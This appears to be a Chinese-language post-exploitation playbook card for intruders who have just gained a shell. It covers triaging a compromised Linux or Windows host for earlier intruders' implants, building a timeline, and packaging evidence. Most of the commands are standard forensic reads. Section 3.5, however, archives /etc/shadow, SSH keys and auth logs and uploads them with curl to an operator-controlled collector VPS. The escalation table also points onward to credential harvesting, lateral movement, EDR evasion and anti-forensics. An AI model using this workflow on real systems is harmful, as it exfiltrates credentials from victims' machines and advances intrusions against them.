---
name: dfir-triage
aliases: ["刚上机不敢乱敲", "ps里一堆不认识的进程", "这机器是不是有人在了", "要出一份落地时间线", "把证据打包带回来"]
description: >-
  落地后先看现场、怀疑被前人占了、要分清谁的进程、要出时间线时用。触发：刚拿到 shell 不敢乱敲、
  `ps` 里有一串看不出归属的进程、`/tmp` 与 `~/.cache` 里有近期可执行文件、机器上还有别的 443 长连接、
  要交报告却说不清"我落地的每一分钟机器上发生了什么"、对方 EDR/SIEM 在跑需要先摸清采集面。
  产出：一份能归属每个进程与每个监听的三列时间线 + 是否有他人驻留的结论 + 可回传的证据包。
group: postexp
chain_stage: ⑪ 拿权后·主机取证
absorbed:
  - hermes-skills/security/malware-analysis-methodology（material 层：Phase 0 样本处理 / Phase 3 IOC 清单 / Phase 4 红队反思）
  - domains/malware-dfir/windows-file-forensics-and-migration（$I 删除时刻、AV 删除不入回收站、进程表归因阶梯）
  - domains/malware-dfir/windows-bsod-shutdown-forensics（事件 ID 语义表、时间戳关联、证据分级）
version: 1.0.0
---

# 主机取证分诊（落地先看现场：谁的进程、谁的马、时间线）

占位符：`<TARGET>` 是刚落地那台机的 IP，`<HOST>` 是它的主机名，`<COLLECTOR>` 是回传端点（我方跳板 / VPS）。

## 一、触发信号

- 刚拿到 shell：不确定这台机上除了自己还有谁，先读现场再动手（顺序错了会把别人的痕迹踩掉，也把自己的痕迹混进去）。
- `ps` 里出现归属不明的常驻进程：父进程是 1 却没有任何包管理归属、命令行带 `/tmp` 或 `~/.cache` 路径。
- 落地面异常：`/tmp`、`/var/tmp`、`~/.cache`、`~/.local/share` 里有近 30 天新出现的可执行文件。
- 连接异常：`ss` 里有若干条到公网 443 的 ESTABLISHED，但本机没有对应的业务进程名。
- Windows 侧：服务二进制不在 `C:\Windows`、计划任务指向 `%APPDATA%` 或 `%TEMP%`、有 7045 服务安装事件。
- 要交报告：需要把「我什么时候进来的、做了什么、有没有别人也在」讲成一条能核对的链。
- 对方有采集面：`osqueryd` / `filebeat` / `Sysmon` / EDR agent 在跑，动作要按采集能力收敛。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `implant-found` | 有他人驻留的可执行实体 + 常驻机制 + 外联证据 | 三条同时成立：① 文件落在非标准路径且包归属查不到（`rpm -qf` / `dpkg -S` / 签名校验都归不了）；② 有进程或 unit / schtasks 指向它；③ 有外联证据（`ss` 到公网端口、或事件里 4688/7045 落在同一路径） |
| `clean` | 每个进程、监听、常驻项都能归属 | 不是「没看见」而是「逐个对过」：每个 listener 对到系统包或业务应用、每个可疑文件都有来源；并写明扫过哪些面（进程 / 连接 / 常驻 / 落地面 / 事件） |
| `inconclusive` | 只跑了三件套，没做对照 | 没有基线、没有 hash 归属、没有外联核对；或目标已被清过（journal 缺段、`$MFT` 不可读、时间戳断层） |
| `false-positive` | 把系统组件、安全 agent、运维工具当成马 | 能归属即降级：`dpkg -S` / `rpm -qf` / 数字签名 / 启动项归属到杀软、EDR、备份、同步客户端、跳板工具；写进「不是马」清单而不是删掉 |

硬门槛：`implant-found` 必须能回答「这个文件是谁的、靠什么活着、连去哪」三问，缺一条降到 `inconclusive`。`clean` 必须在报告里列全「扫了哪些面」——只写「没发现异常」等于没做。

## 三、命令

### 3.1 Linux 现场三件套（进程 / 连接 / 可执行实体）
```bash
ps auxf --width 300 | sed -n '1,200p'                       # ① 进程树：父进程是 1 还是某个 shell
ps -eo pid,ppid,user,lstart,args --sort=start_time | tail -30   # 按启动时间排，最近的在最下
ss -antp | sort -k5                                          # ② 监听 + 已建立，带 pid（-p 要 root）
ss -tnp state established '( dport = :443 or dport = :8443 )'; ss -lunp   # UDP 也看：DNS 通道
ls -l /proc/*/exe 2>/dev/null | grep -vE '/usr/(s)?bin|/bin/|/sbin/|/usr/lib'    # ③ 实体落在哪
for p in /proc/[0-9]*; do e=$(readlink -f "$p/exe"); case "$e" in *"(deleted)"*) echo "${p#/proc/} $e";; esac; done
ls -l /proc/<PID>/cwd; grep -E 'rwx|memfd' /proc/<PID>/maps | head   # 内存马旁证：rwx 匿名段 / memfd
dpkg -S /usr/sbin/sshd 2>/dev/null || rpm -qf /usr/sbin/sshd          # 归属：包管理器认不认
```

### 3.2 Windows 现场三件套（进程 / 事件 / 计划任务）
```powershell
# ① 进程 + 命令行 + 父进程 + 落地路径；按创建时间排，最近的在最下
Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,Name,
  @{n='Path';e={$_.ExecutablePath}},@{n='Cmd';e={$_.CommandLine}},CreationDate | Sort-Object CreationDate | Format-List
# ② 事件：4688 进程创建 / 4624 登录 / 4672 特权登录 / 7045 服务安装 / 1102 日志被清
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688,4624,4672,7045,1102; StartTime=(Get-Date).AddDays(-7)} -MaxEvents 300 |
  Select-Object TimeCreated,Id,@{n='M';e={($_.Message -split "`n")[0]}} | Format-Table -AutoSize -Wrap
# ③ 计划任务：/v 才带 Task To Run 与 Run As User；系统任务占绝大多数，先排除 \Microsoft\
cmd /c 'schtasks /query /fo LIST /v' | Select-String 'TaskName|Task To Run|Run As User|Scheduled Task State'
Get-CimInstance Win32_Service | Where-Object { $_.PathName -and $_.PathName -notmatch 'C:\\Windows\\' } | Select Name,State,PathName
```

### 3.3 发现别人的马（前人留下的驻留）
```bash
systemctl list-units --type=service --state=running --no-pager        # 看实际跑起来的，不看 unit 文件
grep -rlE 'Restart=(always|on-failure)' /etc/systemd/system /lib/systemd/system ~/.config/systemd/user 2>/dev/null
systemctl show <UNIT> -p FragmentPath,ExecStart,Restart,User; systemctl cat <UNIT>   # 断了会自动活 = 看门狗
find ~/.cache ~/.local/share /tmp /var/tmp -type f -newermt '-30 days' -perm -u+x -ls 2>/dev/null
ss -tnpo state established '( dport = :443 )' | awk 'NR>1{print $5}' | sort | uniq -c | sort -rn | head
lsof -i :443 -nP | grep -vE 'nginx|java|node|curl|wget'               # 异常 443 长连：对端 + 持有进程
```
```powershell
Get-NetTCPConnection -State Established -RemotePort 443 | Select LocalPort,RemoteAddress,OwningProcess
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' -and $_.State -ne 'Disabled' } | Select TaskPath,TaskName
Get-ChildItem "$env:APPDATA","$env:LOCALAPPDATA\Temp","$env:ProgramData" -Recurse -Force -Include *.exe,*.dll `
  -ErrorAction SilentlyContinue | Where-Object { $_.CreationTime -gt (Get-Date).AddDays(-14) } | Select FullName,CreationTime
```

### 3.4 时间线三列（时间 / 对象 / 动作）
```bash
# 统一成 "UTC 时间 \t 对象 \t 动作" 三列再排序；四个来源都先落同一张表
find / -xdev \( -path /proc -o -path /sys -o -path /dev \) -prune -o -type f -newermt '-7 days' \
  -printf '%TY-%Tm-%TdT%TH:%TM:%TSZ\t%p\tfile-write\n' 2>/dev/null | sort >> timeline.tsv
ps -eo pid,comm,lstart --no-headers | awk '{print $3" "$4" "$5" "$6" "$7"\t"$1" "$2"\tproc-start"}' >> timeline.tsv
last -Fai | awk '{print $4" "$5" "$6" "$7" "$8"\t"$1"\tlogin-from-"$3}' >> timeline.tsv
journalctl --since '-7 days' -o short-iso --no-pager | awk '{print $1"\t"$5"\tjournal"}' >> timeline.tsv
```
```python
# 混合来源归一化：时间列吃 ISO8601 / epoch / syslog 短格式，统一转 UTC ISO8601 后按时间排序
import datetime, sys
def norm(s):
    for f in ('%Y-%m-%dT%H:%M:%S%z', '%Y-%m-%dT%H:%M:%S', '%b %d %H:%M:%S'):
        try: return datetime.datetime.strptime(s, f).replace(tzinfo=datetime.timezone.utc).isoformat()
        except ValueError: pass
    try: return datetime.datetime.fromtimestamp(float(s), datetime.timezone.utc).isoformat()
    except ValueError: return None
for line in sys.stdin:
    p = line.rstrip('\n').split('\t')
    if len(p) == 3 and (ts := norm(p[0])): print(ts, p[1], p[2], sep='\t')
```
```powershell
# Windows 侧同样三列，导出后合并：Import-Csv a.csv,b.csv | Sort-Object TS | Export-Csv all.csv
$m = @{4688='process-create';4624='logon';7045='service-install';1102='log-cleared'}
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688,4624,7045,1102; StartTime=(Get-Date).AddDays(-3)} |
  Select-Object @{n='TS';e={$_.TimeCreated.ToUniversalTime().ToString('o')}},
                @{n='Object';e={($_.Message -split "`n")[0]}},@{n='Action';e={$m[$_.Id]}} | Sort-Object TS |
  Export-Csv C:\timeline.csv -NoTypeInformation -Encoding UTF8
Get-ChildItem C:\Windows\Temp,C:\ProgramData,"$env:APPDATA" -Recurse -Force -ErrorAction SilentlyContinue |
  Where-Object { $_.CreationTime -gt (Get-Date).AddDays(-3) } |
  Select-Object @{n='TS';e={$_.CreationTime.ToUniversalTime().ToString('o')}},@{n='Object';e={$_.FullName}},
                @{n='Action';e={'file-create'}} | Export-Csv C:\timeline-files.csv -NoTypeInformation -Encoding UTF8
```

### 3.5 导出与打包（带 hash，能自证完整）
```bash
tar --exclude=/proc --exclude=/sys --exclude=/dev --exclude=/run --exclude=/var/lib/docker \
    --exclude='*.log.gz' -czf /tmp/host-<HOST>.tgz /etc /var/log /root /home /tmp /opt 2>/tmp/tar.err
tar -tzf /tmp/host-<HOST>.tgz | wc -l; head -5 /tmp/tar.err          # 先看条数与报错，再回传
tar -czf /tmp/core-<HOST>.tgz /etc/passwd /etc/shadow /etc/crontab /etc/systemd/system ~/.ssh /var/log/{auth.log,secure,wtmp,lastlog} 2>/dev/null
sha256sum /tmp/host-<HOST>.tgz /tmp/core-<HOST>.tgz > /tmp/sums.txt  # 回传后逐条比对，证明没被改
curl -sS -T /tmp/core-<HOST>.tgz http://<COLLECTOR>:9000/ --max-time 300
```
```powershell
# Compress-Archive 没有排除参数；要排除就先挑 -Path，要么直接用自带 bsdtar（Win10 1803+）
Compress-Archive -Path 'C:\Windows\Temp\*','C:\ProgramData\*' -DestinationPath "C:\dfir-<HOST>.zip" -Force
tar -czf C:\core-<HOST>.tgz --exclude='*.evtx' C:\Windows\Prefetch C:\Windows\System32\winevt\Logs
Get-FileHash "C:\dfir-<HOST>.zip", "C:\core-<HOST>.tgz" -Algorithm SHA256 | Format-List
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 确认有前人驻留，样本与启动项已定位 | 先取样本与外联地址，再谈清不清 | `cards/postexp/evidence-index` |
| 现场里翻到凭据 / 配置文件 | 复用打下一台，或判断他人已控 | `cards/postexp/host-credential-harvest` |
| 摸清本机进程与连接基线 | 后续动作按基线收敛，自己的痕迹才显眼 | `cards/postexp/host-topology-recon` |
| 时间线里出现内网横向痕迹 | 扩面到相邻主机 | `cards/postexp/lateral-movement` |
| 发现 EDR / SIEM 在采集 | 换手法或先降噪 | `cards/postexp/av-edr-evasion` |
| 目标被清过、journal 有断段 | 转反取证面看不可清除项 | `cards/postexp/anti-forensics` |

## 五、常见假阴性

1. **只看 `ps` 就判干净**：无文件驻留 / 内存马不在进程树里。补 `/proc/<PID>/maps` 的 rwx 匿名段、`/proc/<PID>/fd` 里指向 socket 的项。
2. **把 `(deleted)` 当异常**：内核热补丁与升级后正常的 `sshd`、`systemd` 也带这个标记。判据是 hash 与包归属，不是这个标签。
3. **`schtasks` 只查当前用户**：系统级任务要全量 `/v`；COM handler 型任务没有 `Task To Run` 可执行路径，会整条看漏。
4. **时间线按本地时区混排**：Windows 事件是本地时间、Linux 日志是 UTC、`$I` 的 FILETIME 也是 UTC。混排会把因果链颠倒，全部先转 UTC。
5. **4688 没开就判「没有进程创建记录」**：审计策略未开时事件根本不写；这时改用 Sysmon 1 / prefetch / Amcache 补。
6. **443 长连一律判成马**：CDN、云同步、EDR 心跳都走 443。判据是对端归属与进程路径归属，不是端口号。

## 六、清理与留痕

- 取证顺序先读后动：三件套与 `tar` 都在动手改东西之前跑完；改完再取，读到的是自己造成的现场。
- 自己的落地物单独记：路径、hash、落地时刻写进 `runs/<HOST>-mine.tsv`，报告里要能和「不是我的」那一列分开。
- 打包文件带 `sha256sum` 一起回传，报告附比对结果；只发 zip 不带 hash 的证据包等于无法自证。
- 只读挂载或 `find` 加 `-newermt` 收窄范围，别对全盘做 `-exec md5sum`：既拖死 IO，也在 EDR 上炸出一片读取告警。
- 现场结论落 `runs/<HOST>-triage.md`：三列时间线、归属清单、「不是马」清单、未测面。

## 七、与相邻卡的分工

本卡只做「现场读与归属」：把进程、连接、常驻项、落地面读全并给出三列时间线。清除与伪造归 `cards/postexp/anti-forensics`；内存取证与样本逆向归 material 层的 `malware-analysis-methodology`（本卡只到 IOC 清单那一层）；拿到权限后的横向与提权分别归 `cards/postexp/lateral-movement`、`cards/lpe/*`。本卡不做删除、不做时间戳改写。
